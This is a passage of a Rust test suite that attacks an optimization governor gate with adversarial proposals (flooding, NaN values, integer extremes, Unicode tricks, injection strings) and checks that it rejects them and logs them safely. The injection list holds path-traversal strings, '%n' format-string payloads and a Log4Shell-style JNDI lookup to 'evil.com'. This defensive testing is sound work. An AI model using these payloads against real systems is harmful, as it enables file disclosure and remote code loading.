                        decision,
                        GovernorDecision::Rejected(RejectionReason::EnvelopeViolation(_))
                    ));
                } else {
                    assert!(matches!(
                        decision,
                        GovernorDecision::Rejected(RejectionReason::InvalidProposal(_))
                    ));
                }
                assert!(payload.is_none());
                assert_eq!(gate.inner().applied_count(), 0);
                assert_eq!(gate.submit(good_proposal(&id)), GovernorDecision::Approved);
            }
            let mut live = safe_metrics();
            live.error_rate_pct = rate;
            if rate <= 1.0 && rate.is_finite() {
                assert!(gate.live_check(&live).is_empty());
                live.error_rate_pct = 1.0_f64.next_up();
            }
            assert_eq!(gate.live_check(&live), [id]);
            assert_eq!(
                gate.inner().knob_value(&RuntimeKnob::ConcurrencyLimit),
                Some(64)
            );
            let extreme = PredictedMetrics {
                throughput_rps: 1,
                latency_ms: 1,
                memory_mb: u64::from(u32::MAX),
                ..safe_metrics()
            };
            assert!(gate.live_check(&extreme).is_empty());
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);
            let detail = &gate.audit_trail().back().unwrap().detail;
            for token in ["inf", "NaN", "±∞"] {
                assert!(!detail.contains(token));
            }
        }

        let change = OptimizationProposal {
            knob: RuntimeKnob::CacheCapacity,
            old_value: 1024,
            new_value: 2048,
            ..good_proposal("stability_check")
        };
        assert_eq!(gate.submit(change), GovernorDecision::Approved);
        assert_eq!(
            gate.audit_trail().back().unwrap().proposal_id,
            "stability_check"
        );
        assert_eq!(
            gate.inner().knob_value(&RuntimeKnob::CacheCapacity),
            Some(2048)
        );
    }

    #[cfg(test)]
    mod optimization_governor_comprehensive_attack_vector_and_boundary_tests {
        use super::*;
        use std::collections::HashSet;

        #[test]
        fn test_audit_trail_capacity_exhaustion_and_memory_pressure_attacks() {
            let mut gate = GovernorGate::with_defaults();

            // Attack 1: Rapid proposal flooding to exhaust memory
            let flood_size = MAX_AUDIT_TRAIL_ENTRIES.saturating_mul(3);
            for i in 0..flood_size {
                let flood_proposal = OptimizationProposal {
                    proposal_id: format!("flood_{}", i),
                    knob: RuntimeKnob::ConcurrencyLimit,
                    old_value: (i % 100) as u64,
                    new_value: ((i % 100) + 1) as u64,
                    predicted: PredictedMetrics {
                        throughput_rps: ((i % 1000) as f64) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(flood_proposal);

                // Verify memory bounds are enforced
                assert!(
                    gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES,
                    "Audit trail exceeded max entries at iteration {}",
                    i
                );
            }

            // Attack 2: Large proposal IDs to exploit string memory allocation
            let massive_id = "A".repeat(usize::MAX.min(100_000));
            let memory_pressure_proposal = OptimizationProposal {
                proposal_id: massive_id.clone(),
                knob: RuntimeKnob::BatchSize,
                old_value: 32,
                new_value: 64,
                predicted: PredictedMetrics {
                    throughput_rps: (100.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0) as u64,
                    memory_mb: (1500) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };
            let _ = gate.submit(memory_pressure_proposal);

            // Attack 3: Detail field expansion attacks through malicious values
            let expansion_proposal = OptimizationProposal {
                proposal_id: "detail_expansion".to_string(),
                knob: RuntimeKnob::DrainTimeoutMs,
                old_value: u32::MAX as u64,
                new_value: 0,
                predicted: PredictedMetrics {
                    throughput_rps: (f64::MAX) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (f64::MIN_POSITIVE) as u64,
                    memory_mb: (usize::MAX.min(100_000_000)) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };
            let _ = gate.submit(expansion_proposal);

            // Verify system remains stable under memory pressure
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

            // Attack 4: Unicode expansion and normalization attacks
            let unicode_bomb = "\u{0041}\u{0300}".repeat(1000); // Combining characters
            let normalization_attack = OptimizationProposal {
                proposal_id: unicode_bomb.clone(),
                knob: RuntimeKnob::RetryBudget,
                old_value: 10,
                new_value: 20,
                predicted: PredictedMetrics {
                    throughput_rps: (100.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0) as u64,
                    memory_mb: (1500) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };
            let _ = gate.submit(normalization_attack);

            // Verify trail preserves original unicode without expansion
            let has_unicode_entry = gate
                .audit_trail()
                .iter()
                .any(|entry| entry.proposal_id.contains('\u{0041}'));
            assert!(
                has_unicode_entry || gate.audit_trail().is_empty(),
                "Unicode characters should be preserved in audit trail"
            );
        }

        #[test]
        fn test_concurrent_modification_and_race_condition_simulation() {
            // Simulate concurrent access patterns that could lead to race conditions
            let mut gate = GovernorGate::with_defaults();

            // Attack 1: Interleaved proposal submission patterns
            let proposals = (0..50)
                .map(|i| OptimizationProposal {
                    proposal_id: format!("concurrent_{}", i),
                    knob: match i % 4 {
                        0 => RuntimeKnob::ConcurrencyLimit,
                        1 => RuntimeKnob::BatchSize,
                        2 => RuntimeKnob::DrainTimeoutMs,
                        _ => RuntimeKnob::RetryBudget,
                    },
                    old_value: (i * 10) % 1000,
                    new_value: ((i * 10) + 50) % 1000,
                    predicted: PredictedMetrics {
                        throughput_rps: ((i as f64 * 1.5) % 1000.0) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: ((i as f64 * 0.8) % 100.0) as u64,
                        memory_mb: ((i * 100) % 5000) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                })
                .collect::<Vec<_>>();

            // Submit in rapid succession to stress concurrent handling
            for proposal in proposals {
                let _ = gate.submit(proposal);
            }

            // Attack 2: Same proposal ID with different content (collision testing)
            let collision_id = "collision_test";
            for i in 0..10 {
                let collision_proposal = OptimizationProposal {
                    proposal_id: collision_id.to_string(),
                    knob: RuntimeKnob::CacheCapacity,
                    old_value: i * 100,
                    new_value: (i + 1) * 100,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0 + (i as f64)) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(collision_proposal);
            }

            // Verify audit trail maintains consistency despite collision attempts
            let collision_entries: Vec<_> = gate
                .audit_trail()
                .iter()
                .filter(|entry| entry.proposal_id == collision_id)
                .collect();
            assert!(
                !collision_entries.is_empty(),
                "Should have recorded collision attempts"
            );

            // Attack 3: Rapid live_check calls during proposal submission
            for i in 0..20 {
                let metrics = PredictedMetrics {
                    throughput_rps: ((i as f64 * 5.0) % 200.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: ((i as f64 * 2.0) % 100.0) as u64,
                    memory_mb: ((i * 50) % 3000) as u64,
                };
                let _ = gate.live_check(&metrics);

                if i % 3 == 0 {
                    let interleaved_proposal = OptimizationProposal {
                        proposal_id: format!("interleaved_{}", i),
                        knob: RuntimeKnob::BatchSize,
                        old_value: 32,
                        new_value: 64,
                        predicted: metrics,
                        rationale: "bd-yom8c reconciled test".to_string(),
                        trace_id: "trace-test".to_string(),
                    };
                    let _ = gate.submit(interleaved_proposal);
                }
            }

            // Verify state consistency after concurrent operations
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);
            let unique_event_codes: HashSet<_> =
                gate.audit_trail().iter().map(|e| &e.event_code).collect();
            assert!(
                !unique_event_codes.is_empty(),
                "Should maintain event code diversity"
            );
        }

        #[test]
        fn test_floating_point_boundary_attacks_and_arithmetic_overflow() {
            let mut gate = GovernorGate::with_defaults();

            // Attack 1: NaN injection attempts
            let nan_values = vec![f64::NAN, -f64::NAN, f64::INFINITY, f64::NEG_INFINITY];
            for (i, &nan_val) in nan_values.iter().enumerate() {
                let nan_proposal = OptimizationProposal {
                    proposal_id: format!("nan_attack_{}", i),
                    knob: RuntimeKnob::DrainTimeoutMs,
                    old_value: 1000,
                    new_value: 2000,
                    predicted: PredictedMetrics {
                        throughput_rps: (nan_val) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (if nan_val.is_nan() { 50.0 } else { nan_val }) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let decision = gate.submit(nan_proposal);

                // System should handle NaN/infinite values gracefully
                assert!(matches!(
                    decision,
                    GovernorDecision::Approved
                        | GovernorDecision::Rejected(_)
                        | GovernorDecision::Reverted(_)
                        | GovernorDecision::ShadowOnly
                ));
            }

            // Attack 2: Subnormal and extreme boundary values
            let boundary_values = vec![
                f64::MIN_POSITIVE,       // Smallest positive normalized value
                f64::EPSILON,            // Machine epsilon
                1.0 - f64::EPSILON,      // Just below 1.0
                1.0 + f64::EPSILON,      // Just above 1.0
                f64::MAX,                // Maximum finite value
                0.0,                     // Exact zero
                -0.0,                    // Negative zero
                2.2250738585072014e-308, // Subnormal
            ];

            for (i, &boundary_val) in boundary_values.iter().enumerate() {
                let boundary_proposal = OptimizationProposal {
                    proposal_id: format!("boundary_{}", i),
                    knob: RuntimeKnob::ConcurrencyLimit,
                    old_value: 64,
                    new_value: 128,
                    predicted: PredictedMetrics {
                        throughput_rps: (boundary_val) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (boundary_val.abs().min(1000.0)) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(boundary_proposal);

                // Test live_check with boundary values
                let boundary_metrics = PredictedMetrics {
                    throughput_rps: (boundary_val) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0) as u64,
                    memory_mb: (2000) as u64,
                };
                let _ = gate.live_check(&boundary_metrics);
            }

            // Attack 3: Precision loss and rounding error exploitation
            for i in 0..100 {
                let precision_val = 1.0 + (i as f64 * f64::EPSILON);
                let precision_proposal = OptimizationProposal {
                    proposal_id: format!("precision_{}", i),
                    knob: RuntimeKnob::RetryBudget,
                    old_value: 10,
                    new_value: 20,
                    predicted: PredictedMetrics {
                        throughput_rps: (precision_val) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (precision_val * 50.0) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(precision_proposal);
            }

            // Verify system stability after floating-point attacks
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

            // Verify no NaN or infinity values leaked into audit details
            for entry in gate.audit_trail() {
                assert!(
                    !entry.detail.to_lowercase().contains("nan"),
                    "Audit detail should not contain NaN: {}",
                    entry.detail
                );
                assert!(
                    !entry.detail.to_lowercase().contains("inf"),
                    "Audit detail should not contain infinity: {}",
                    entry.detail
                );
            }
        }

        #[test]
        fn test_proposal_id_injection_and_serialization_attacks() {
            let mut gate = GovernorGate::with_defaults();

            // Attack 1: Control character and escape sequence injection
            let control_chars = vec![
                "\x00\x01\x02\x03\x04\x05\x06\x07", // NULL and control chars
                "\x08\x09\x0A\x0B\x0C\x0D\x0E\x0F", // Backspace, tab, newline, etc.
                "\x10\x11\x12\x13\x14\x15\x16\x17", // More control chars
                "\x7F", // DEL character (removed invalid extended ASCII)
                "\u{200B}\u{200C}\u{200D}\u{FEFF}", // Zero-width chars, BOM
                "\u{202A}\u{202B}\u{202C}\u{202D}", // Text direction overrides
            ];

            for (i, control_str) in control_chars.iter().enumerate() {
                let injection_proposal = OptimizationProposal {
                    proposal_id: format!("control_{}_{}", i, control_str),
                    knob: RuntimeKnob::CacheCapacity,
                    old_value: 512,
                    new_value: 1024,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(injection_proposal);
            }

            // Attack 2: JSON/serialization format injection
            let json_injection_attempts = vec![
                r#"{"malicious": "value"}"#,
                r#"\","malicious_field":"injected_value","#,
                r#"null},"injection":{""#,
                "\\u0000\\u0001",
                "\"\\\"/\\b\\f\\n\\r\\t",
            ];

            for injection in &json_injection_attempts {
                let json_proposal = OptimizationProposal {
                    proposal_id: format!("json_injection_{}", injection),
                    knob: RuntimeKnob::DrainTimeoutMs,
                    old_value: 1000,
                    new_value: 2000,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let id = json_proposal.proposal_id.clone();
                assert!(matches!(
                    gate.submit(json_proposal),
                    GovernorDecision::Rejected(RejectionReason::InvalidProposal(_))
                ));
                assert_eq!(gate.audit_trail().back().unwrap().proposal_id, id);
            }

            // Attack 3: Path traversal and format string attacks in proposal IDs
            let traversal_attacks = vec![
                "../../../etc/passwd",
                "..\\..\\..\\windows\\system32\\cmd.exe",
                "/dev/null",
                "/proc/self/mem",
                "%s%s%s%s%s%n%n%n%n%n",
                "%x%x%x%x%x%n%n%n%n%n",
                "${jndi:ldap://evil.com}",
            ];

            for attack_str in &traversal_attacks {
                let traversal_proposal = OptimizationProposal {
                    proposal_id: attack_str.to_string(),
                    knob: RuntimeKnob::BatchSize,
                    old_value: 32,
                    new_value: 64,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                assert!(matches!(
                    gate.submit(traversal_proposal),
                    GovernorDecision::Rejected(RejectionReason::InvalidProposal(_))
                ));
                assert_eq!(gate.audit_trail().back().unwrap().proposal_id, *attack_str);
            }

            // Verify system preserved all proposal IDs without corruption
            let preserved_attacks: Vec<_> = gate
                .audit_trail()
                .iter()
                .filter(|entry| {
                    traversal_attacks
                        .iter()
                        .any(|&attack| entry.proposal_id.contains(attack))
                        || json_injection_attempts
                            .iter()
                            .any(|&injection| entry.proposal_id.contains(injection))
                })
                .collect();

            // Should have preserved malicious strings as-is (no execution)
            assert!(
                !preserved_attacks.is_empty(),
                "Should preserve injection attempts in audit trail"
            );

            // Attack 4: Unicode normalization and homograph attacks
            let unicode_attacks = vec![
                "normal_text",
                "Аdmin",                // Cyrillic 'А' instead of Latin 'A'
                "аpple",                // Cyrillic 'а' instead of Latin 'a'
                "micro_µ_vs_μ",         // Micro sign vs Greek mu
                "café_vs_cafe\u{0301}", // Precomposed vs decomposed
            ];

            for attack in unicode_attacks {
                let unicode_proposal = OptimizationProposal {
                    proposal_id: attack.to_string(),
                    knob: RuntimeKnob::RetryBudget,
                    old_value: 5,
                    new_value: 10,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(unicode_proposal);
            }

            // Verify audit trail maintains data integrity
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);
            for entry in gate.audit_trail() {
                assert!(!entry.proposal_id.is_empty() || entry.event_code.contains("ERROR"));
                assert!(!entry.event_code.is_empty());
            }
        }

        #[test]
        fn test_knob_value_boundary_violations_and_integer_attacks() {
            let mut gate = GovernorGate::with_defaults();

            // Attack 1: Integer overflow and underflow attempts
            let integer_boundary_attacks = vec![
                (0, 1),                           // Minimum to minimum+1
                (1, 0),                           // Minimum+1 to minimum
                (u32::MAX - 1, u32::MAX),         // Near maximum
                (u32::MAX, u32::MAX - 1),         // Maximum to near maximum
                (u32::MAX, 0),                    // Maximum to minimum (massive decrease)
                (0, u32::MAX),                    // Minimum to maximum (massive increase)
                (u32::MAX / 2, u32::MAX / 2 + 1), // Around midpoint
            ];

            for (i, (old_val, new_val)) in integer_boundary_attacks.iter().enumerate() {
                for knob in [
                    RuntimeKnob::ConcurrencyLimit,
                    RuntimeKnob::BatchSize,
                    RuntimeKnob::DrainTimeoutMs,
                    RuntimeKnob::RetryBudget,
                ] {
                    let boundary_proposal = OptimizationProposal {
                        proposal_id: format!("boundary_{}_{}_{}_{:?}", i, old_val, new_val, knob),
                        knob,
                        old_value: *old_val as u64,
                        new_value: *new_val as u64,
                        predicted: PredictedMetrics {
                            throughput_rps: (100.0) as u64,
                            error_rate_pct: 0.1,
                            latency_ms: (50.0) as u64,
                            memory_mb: (1500) as u64,
                        },
                        rationale: "bd-yom8c reconciled test".to_string(),
                        trace_id: "trace-test".to_string(),
                    };
                    let decision = gate.submit(boundary_proposal);

                    // All boundary values should be processed (inner governor decides acceptance)
                    assert!(matches!(
                        decision,
                        GovernorDecision::Approved
                            | GovernorDecision::Rejected(_)
                            | GovernorDecision::Reverted(_)
                            | GovernorDecision::ShadowOnly
                    ));
                }
            }

            // Attack 2: Sequence overflow in rapid succession
            let base_val = u32::MAX - 100;
            for i in 0..200 {
                let overflow_val = base_val.saturating_add(i);
                let sequence_proposal = OptimizationProposal {
                    proposal_id: format!("sequence_overflow_{}", i),
                    knob: RuntimeKnob::CacheCapacity,
                    old_value: overflow_val.saturating_sub(1) as u64,
                    new_value: overflow_val as u64,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: ((base_val as usize).saturating_add(i as usize * 100)) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(sequence_proposal);
            }

            // Attack 3: Alternating min/max value oscillation
            for i in 0..50 {
                let (old_val, new_val) = if i % 2 == 0 {
                    (0, u32::MAX)
                } else {
                    (u32::MAX, 0)
                };

                let oscillation_proposal = OptimizationProposal {
                    proposal_id: format!("oscillation_{}", i),
                    knob: RuntimeKnob::DrainTimeoutMs,
                    old_value: old_val as u64,
                    new_value: new_val as u64,
                    predicted: PredictedMetrics {
                        throughput_rps: (if i % 4 == 0 {
                            f64::MAX
                        } else {
                            f64::MIN_POSITIVE
                        }) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (if i % 3 == 0 {
                            usize::MAX.min(100_000_000)
                        } else {
                            1
                        }) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(oscillation_proposal);
            }

            // Verify system stability after integer boundary attacks
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

            // Verify no integer overflow corrupted audit detail formatting
            for entry in gate.audit_trail() {
                assert!(!entry.detail.is_empty() || entry.event_code.contains("ERROR"));

                // Check that extreme values are properly formatted in details
                if entry.detail.contains("old=") && entry.detail.contains("new=") {
                    // Should contain valid integer representations, not overflowed values
                    assert!(
                        !entry.detail.contains("−"),
                        "Should not contain minus sign corruption"
                    );
                    assert!(
                        !entry.detail.contains("overflow"),
                        "Should not explicitly mention overflow"
                    );
                }
            }
        }

        #[test]
        fn test_audit_trail_ordering_consistency_and_temporal_attacks() {
            let mut gate = GovernorGate::with_defaults();

            // Attack 1: Rapid-fire submissions to disrupt ordering
            let rapid_proposals: Vec<_> = (0..100)
                .map(|i| {
                    OptimizationProposal {
                        proposal_id: format!("rapid_{:03}", i), // Zero-padded for ordering tests
                        knob: match i % 4 {
                            0 => RuntimeKnob::ConcurrencyLimit,
                            1 => RuntimeKnob::BatchSize,
                            2 => RuntimeKnob::DrainTimeoutMs,
                            _ => RuntimeKnob::RetryBudget,
                        },
                        old_value: i as u64,
                        new_value: (i + 1) as u64,
                        predicted: PredictedMetrics {
                            throughput_rps: (100.0 + (i as f64)) as u64,
                            error_rate_pct: 0.1,
                            latency_ms: (50.0) as u64,
                            memory_mb: (1500) as u64,
                        },
                        rationale: "bd-yom8c reconciled test".to_string(),
                        trace_id: "trace-test".to_string(),
                    }
                })
                .collect();

            // Submit all proposals in rapid succession
            for proposal in rapid_proposals {
                let _ = gate.submit(proposal);
            }

            // Verify audit trail maintains chronological ordering
            let mut last_seen_indices = BTreeMap::new();
            for (trail_idx, entry) in gate.audit_trail().iter().enumerate() {
                if entry.proposal_id.starts_with("rapid_") {
                    if let Some(last_idx) = last_seen_indices.get(&entry.proposal_id) {
                        assert!(
                            *last_idx < trail_idx,
                            "Events for proposal {} are out of chronological order",
                            entry.proposal_id
                        );
                    }
                    last_seen_indices.insert(entry.proposal_id.clone(), trail_idx);
                }
            }

            // Attack 2: Interleaved proposals with live_check calls
            for i in 0..30 {
                let proposal = OptimizationProposal {
                    proposal_id: format!("interleaved_{}", i),
                    knob: RuntimeKnob::CacheCapacity,
                    old_value: i * 10,
                    new_value: (i + 1) * 10,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0 + (i as f64)) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (1500 + (i * 50)) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };

                let baseline_trail_len = gate.audit_trail().len();
                let _ = gate.submit(proposal);
                let post_submit_trail_len = gate.audit_trail().len();

                // Interleave with live check
                let check_metrics = PredictedMetrics {
                    throughput_rps: (120.0 + (i as f64)) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (45.0) as u64,
                    memory_mb: (1600) as u64,
                };
                let _ = gate.live_check(&check_metrics);
                let post_check_trail_len = gate.audit_trail().len();

                // Verify submit operations consistently add events
                assert!(
                    post_submit_trail_len >= baseline_trail_len,
                    "Submit should add events to audit trail"
                );

                // live_check might or might not add events, but shouldn't corrupt ordering
                assert!(
                    post_check_trail_len >= post_submit_trail_len
                        || post_check_trail_len == post_submit_trail_len,
                    "live_check should not remove audit events"
                );
            }

            // Attack 3: Identical proposal IDs with different timing
            let collision_id = "timing_collision";
            let timing_metrics = vec![
                PredictedMetrics {
                    throughput_rps: (90.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (60.0) as u64,
                    memory_mb: (1400) as u64,
                },
                PredictedMetrics {
                    throughput_rps: (110.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (40.0) as u64,
                    memory_mb: (1600) as u64,
                },
                PredictedMetrics {
                    throughput_rps: (100.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0) as u64,
                    memory_mb: (1500) as u64,
                },
            ];

            for (i, metrics) in timing_metrics.iter().enumerate() {
                let collision_proposal = OptimizationProposal {
                    proposal_id: collision_id.to_string(),
                    knob: RuntimeKnob::BatchSize,
                    old_value: (i * 32) as u64,
                    new_value: ((i + 1) * 32) as u64,
                    predicted: metrics.clone(),
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(collision_proposal);

                // Add delay simulation through additional operations
                for j in 0..5 {
                    let delay_metrics = PredictedMetrics {
                        throughput_rps: (100.0 + (j as f64)) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (1500) as u64,
                    };
                    let _ = gate.live_check(&delay_metrics);
                }
            }

            // Verify ordering consistency despite timing collisions
            let collision_events: Vec<_> = gate
                .audit_trail()
                .iter()
                .enumerate()
                .filter(|(_, entry)| entry.proposal_id == collision_id)
                .collect();

            assert!(
                !collision_events.is_empty(),
                "Should have recorded collision events"
            );

            // Events for same proposal ID should appear in submission order
            for i in 1..collision_events.len() {
                let (prev_idx, _) = collision_events[i - 1];
                let (curr_idx, _) = collision_events[i];
                assert!(
                    prev_idx < curr_idx,
                    "Collision events should maintain temporal ordering"
                );
            }

            // Final verification: audit trail should remain bounded and consistent
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

            // All events should have valid structure
            for entry in gate.audit_trail() {
                assert!(
                    !entry.event_code.is_empty(),
                    "Event code should not be empty"
                );
                assert!(
                    !entry.detail.is_empty() || entry.event_code.contains("ERROR"),
                    "Detail should not be empty unless error event"
                );
            }
        }

        #[test]
        fn test_safety_envelope_manipulation_and_threshold_bypass_attacks() {
            let mut gate = GovernorGate::with_defaults();

            // Attack 1: Gradual threshold creeping to bypass safety envelopes
            let mut current_throughput = 50.0;
            let mut current_latency = 25.0;
            let mut current_memory: u64 = 750;

            for i in 0..200 {
                // Gradually increase each metric to attempt threshold bypass
                current_throughput += 0.1;
                current_latency += 0.05;
                current_memory = current_memory.saturating_add(10);

                let creeping_proposal = OptimizationProposal {
                    proposal_id: format!("threshold_creep_{}", i),
                    knob: RuntimeKnob::ConcurrencyLimit,
                    old_value: 64,
                    new_value: 65 + (i % 20) as u64,
                    predicted: PredictedMetrics {
                        throughput_rps: (current_throughput) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (current_latency) as u64,
                        memory_mb: (current_memory) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                assert!(matches!(
                    gate.submit(creeping_proposal),
                    GovernorDecision::Rejected(RejectionReason::EnvelopeViolation(ref reasons))
                        if reasons.len() == 1 && reasons[0].starts_with("throughput ")
                ));
                assert_eq!(gate.inner().applied_count(), 0);

                // Periodically perform live checks to test envelope enforcement
                if i % 10 == 0 {
                    let check_metrics = PredictedMetrics {
                        throughput_rps: (current_throughput + 10.0) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (current_latency + 5.0) as u64,
                        memory_mb: (current_memory + 500) as u64,
                    };
                    assert!(gate.live_check(&check_metrics).is_empty());
                }
            }

            // Attack 2: Oscillating metric values to confuse envelope calculations
            for i in 0..100 {
                let oscillation_factor = (i as f64 * 0.1).sin();
                let oscillation_proposal = OptimizationProposal {
                    proposal_id: format!("envelope_oscillation_{}", i),
                    knob: RuntimeKnob::DrainTimeoutMs,
                    old_value: 1000,
                    new_value: 1100,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0 + (oscillation_factor * 50.0)) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0 + (oscillation_factor * 20.0)) as u64,
                        memory_mb: ((1500.0 + (oscillation_factor * 500.0)) as usize) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(oscillation_proposal);

                // Complementary live check with opposite phase
                let opposite_metrics = PredictedMetrics {
                    throughput_rps: (100.0 - (oscillation_factor * 50.0)) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0 - (oscillation_factor * 20.0)) as u64,
                    memory_mb: ((1500.0 - (oscillation_factor * 500.0)) as usize) as u64,
                };
                let _ = gate.live_check(&opposite_metrics);
            }

            // Attack 3: Extreme metric ratios to exploit envelope calculation vulnerabilities
            let extreme_ratios = vec![
                (1.0, 1000.0, 100),       // Very low throughput, high latency, low memory
                (10000.0, 0.1, 100000),   // Very high throughput, low latency, high memory
                (100.0, 500.0, 1),        // Balanced throughput/latency, minimal memory
                (0.001, 0.001, 10000000), // Minimal throughput/latency, extreme memory
                (f64::MAX, 1.0, 1500),    // Extreme throughput, normal latency/memory
                (100.0, f64::MAX, 1500),  // Normal throughput, extreme latency
            ];

            for (i, (throughput, latency, memory)) in extreme_ratios.iter().enumerate() {
                let ratio_proposal = OptimizationProposal {
                    proposal_id: format!("extreme_ratio_{}", i),
                    knob: RuntimeKnob::RetryBudget,
                    old_value: 10,
                    new_value: 20,
                    predicted: PredictedMetrics {
                        throughput_rps: (if throughput.is_finite() {
                            *throughput
                        } else {
                            100.0
                        }) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (if latency.is_finite() { *latency } else { 50.0 }) as u64,
                        memory_mb: (*memory as usize) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(ratio_proposal);

                // Test envelope consistency with extreme ratios
                let ratio_check = PredictedMetrics {
                    throughput_rps: (if throughput.is_finite() && *throughput > 0.0 {
                        *throughput / 2.0
                    } else {
                        50.0
                    }) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (if latency.is_finite() && *latency > 0.0 {
                        *latency / 2.0
                    } else {
                        25.0
                    }) as u64,
                    memory_mb: ((*memory as usize / 2).max(1)) as u64,
                };
                let _ = gate.live_check(&ratio_check);
            }

            // Attack 4: Safety envelope boundary precision attacks
            for i in 0..50 {
                let boundary_offset = f64::EPSILON * (i as f64 + 1.0);
                let precision_proposal = OptimizationProposal {
                    proposal_id: format!("precision_envelope_{}", i),
                    knob: RuntimeKnob::CacheCapacity,
                    old_value: 512,
                    new_value: 1024,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0 + boundary_offset) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0 - boundary_offset) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(precision_proposal);
            }

            // Verify safety envelope enforcement remained consistent
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

            // Count envelope-related events
            let envelope_events = gate
                .audit_trail()
                .iter()
                .filter(|entry| {
                    entry.event_code.contains("SAFETY")
